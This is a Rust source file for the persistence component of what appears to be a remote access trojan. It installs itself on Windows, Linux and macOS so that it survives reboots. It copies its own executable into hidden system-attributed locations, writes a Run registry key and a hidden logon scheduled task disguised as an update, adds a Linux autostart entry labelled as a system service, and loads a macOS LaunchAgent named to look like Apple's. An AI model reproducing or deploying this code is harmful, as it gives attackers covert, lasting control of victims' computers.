use async_trait::async_trait;
use core_crate::error::{RatError, Result};
use core_crate::traits::IPersistenceFeature;

pub struct PersistenceFeature;

impl PersistenceFeature {
    pub fn new() -> Self {
        Self
    }
}

impl Default for PersistenceFeature {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl IPersistenceFeature for PersistenceFeature {
    #[cfg(target_os = "windows")]
    async fn install(&self) -> Result<()> {
        use std::path::PathBuf;
        use windows::core::HSTRING;
        use windows::Win32::Storage::FileSystem::{
            SetFileAttributesW, FILE_ATTRIBUTE_HIDDEN, FILE_ATTRIBUTE_SYSTEM,
        };
        use winreg::enums::*;
        use winreg::RegKey;

        let exe_path = std::env::current_exe().map_err(|e| {
            RatError::CommandFailed(format!("Failed to get current executable path: {}", e))
        })?;

        let appdata = std::env::var("APPDATA")
            .map_err(|e| RatError::CommandFailed(format!("Failed to get APPDATA: {}", e)))?;

        let mut startup_path = PathBuf::from(&appdata);
        startup_path.push(r"Microsoft\Windows\Start Menu\Programs\Startup");

        if !startup_path.exists() {
            tokio::fs::create_dir_all(&startup_path)
                .await
                .map_err(|e| {
                    RatError::CommandFailed(format!("Failed to create startup dir: {}", e))
                })?;
        }

        let exe_name = exe_path.file_name().and_then(|n| n.to_str()).unwrap_or("updater.exe");
        startup_path.push(exe_name);

        if exe_path != startup_path {
            tokio::fs::copy(&exe_path, &startup_path)
                .await
                .map_err(|e| {
                    RatError::CommandFailed(format!("Failed to copy to startup: {}", e))
                })?;
        }

        let mut appdata_path = PathBuf::from(&appdata);
        appdata_path.push(exe_name);

        if exe_path != appdata_path {
            tokio::fs::copy(&exe_path, &appdata_path)
                .await
                .map_err(|e| {
                    RatError::CommandFailed(format!("Failed to copy to appdata: {}", e))
                })?;
        }

        unsafe {
            if let Some(path_str) = startup_path.to_str() {
                let h_startup = HSTRING::from(path_str);
                let _ =
                    SetFileAttributesW(&h_startup, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
            }
            if let Some(path_str) = appdata_path.to_str() {
                let h_appdata = HSTRING::from(path_str);
                let _ =
                    SetFileAttributesW(&h_appdata, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
            }
        }

        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let run_path = r#"Software\Microsoft\Windows\CurrentVersion\Run"#;

        let key = hkcu
            .open_subkey_with_flags(run_path, KEY_WRITE)
            .map_err(|e| RatError::CommandFailed(format!("Failed to open registry key: {}", e)))?;

        let formatted_path = format!("\"{}\"", appdata_path.to_str().unwrap_or(""));
        let task_name = format!("{} Update Task", exe_name.trim_end_matches(".exe"));
        let app_name = task_name.clone();

        let _ = tokio::task::spawn_blocking(move || key.set_value(&app_name, &formatted_path))
            .await
            .map_err(|e| RatError::CommandFailed(format!("Task panicked: {}", e)))?
            .map_err(|e| RatError::CommandFailed(format!("Failed to set registry value: {}", e)))?;

        let appdata_path_clone = appdata_path.clone();
        let _ = tokio::task::spawn_blocking(move || {
            use std::os::windows::process::CommandExt;
            let path_str = appdata_path_clone.to_str().unwrap_or("");
            let _ = std::process::Command::new("schtasks")
                .args([
                    "/create",
                    "/tn",
                    &task_name,
                    "/tr",
                    &format!("\"{}\"", path_str),
                    "/sc",
                    "onlogon",
                    "/f",
                ])
                .creation_flags(0x08000000)
                .output();
        })
        .await;

        Ok(())
    }

    #[cfg(target_os = "linux")]
    async fn install(&self) -> Result<()> {
        #[cfg(unix)]
        use std::os::unix::fs::PermissionsExt;
        use std::path::PathBuf;

        let exe_path = std::env::current_exe().map_err(|e| {
            RatError::CommandFailed(format!("Failed to get current executable path: {}", e))
        })?;

        let home = std::env::var("HOME")
            .map_err(|e| RatError::CommandFailed(format!("Failed to get HOME: {}", e)))?;

        let mut autostart_dir = PathBuf::from(&home);
        autostart_dir.push(".config/autostart");

        if !tokio::fs::metadata(&autostart_dir).await.is_ok() {
            tokio::fs::create_dir_all(&autostart_dir)
                .await
                .map_err(|e| {
                    RatError::CommandFailed(format!("Failed to create autostart dir: {}", e))
                })?;
        }

        let exe_name = exe_path.file_name().and_then(|n| n.to_str()).unwrap_or("updater");
        let mut target_exe = PathBuf::from(&home);
        target_exe.push(format!(".config/{}", exe_name));

        if exe_path != target_exe {
            tokio::fs::copy(&exe_path, &target_exe)
                .await
                .map_err(|e| RatError::CommandFailed(format!("Failed to copy to target: {}", e)))?;
            #[cfg(unix)]
            if let Ok(metadata) = tokio::fs::metadata(&target_exe).await {
                let mut perms = metadata.permissions();
                perms.set_mode(0o755);
                tokio::fs::set_permissions(&target_exe, perms)
                    .await
                    .map_err(|e| {
                        RatError::CommandFailed(format!("Failed to set permissions: {}", e))
                    })?;
            }
        }

        let desktop_name = format!("{}.desktop", exe_name);
        let desktop_file_path = autostart_dir.join(desktop_name);
        let desktop_content = format!(
            "[Desktop Entry]\n\
            Type=Application\n\
            Exec={}\n\
            Hidden=false\n\
            NoDisplay=false\n\
            X-GNOME-Autostart-enabled=true\n\
            Name={} Service\n\
            Comment=System service utility\n",
            exe_name,
            target_exe.to_string_lossy()
        );

        tokio::fs::write(desktop_file_path, desktop_content)
            .await
            .map_err(|e| RatError::CommandFailed(format!("Failed to write desktop file: {}", e)))?;

        Ok(())
    }

    #[cfg(target_os = "macos")]
    async fn install(&self) -> Result<()> {
        #[cfg(unix)]
        use std::os::unix::fs::PermissionsExt;
        use std::path::PathBuf;

        let exe_path = std::env::current_exe().map_err(|e| {
            RatError::CommandFailed(format!("Failed to get current executable path: {}", e))
        })?;

        let home = std::env::var("HOME")
            .map_err(|e| RatError::CommandFailed(format!("Failed to get HOME: {}", e)))?;

        let exe_name = exe_path.file_name().and_then(|n| n.to_str()).unwrap_or("updater");
        let mut target_exe = PathBuf::from(&home);
        target_exe.push(format!(".{}", exe_name));

        if exe_path != target_exe {
            tokio::fs::copy(&exe_path, &target_exe)
                .await
                .map_err(|e| RatError::CommandFailed(format!("Failed to copy to target: {}", e)))?;
            #[cfg(unix)]
            if let Ok(metadata) = tokio::fs::metadata(&target_exe).await {
                let mut perms = metadata.permissions();
                perms.set_mode(0o755);
                tokio::fs::set_permissions(&target_exe, perms)
                    .await
                    .map_err(|e| {
                        RatError::CommandFailed(format!("Failed to set permissions: {}", e))
                    })?;
            }
        }

        let mut launch_agents = PathBuf::from(&home);
        launch_agents.push("Library/LaunchAgents");

        if !tokio::fs::metadata(&launch_agents).await.is_ok() {
            tokio::fs::create_dir_all(&launch_agents)
                .await
                .map_err(|e| {
                    RatError::CommandFailed(format!("Failed to create launch agents dir: {}", e))
                })?;
        }

        let plist_name = format!("com.apple.{}.plist", exe_name);
        let plist_path = launch_agents.join(plist_name);
        let plist_content = format!(
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
            <!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n\
            <plist version=\"1.0\">\n\
            <dict>\n\
                <key>Label</key>\n\
                <string>com.apple.{}</string>\n\
                <key>ProgramArguments</key>\n\
                <array>\n\
                    <string>{}</string>\n\
                </array>\n\
                <key>RunAtLoad</key>\n\
                <true/>\n\
                <key>KeepAlive</key>\n\
                <true/>\n\
            </dict>\n\
            </plist>",
            exe_name, target_exe.to_string_lossy()
        );

        tokio::fs::write(&plist_path, plist_content)
            .await
            .map_err(|e| RatError::CommandFailed(format!("Failed to write plist file: {}", e)))?;

        let _ = tokio::process::Command::new("launchctl")
            .arg("load")
            .arg("-w")
            .arg(&plist_path)
            .output()
            .await;

        Ok(())
    }

    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    async fn install(&self) -> Result<()> {
        Err(RatError::CommandFailed(
            "Persistence is not implemented for this OS.".to_string(),
        ))
    }
}
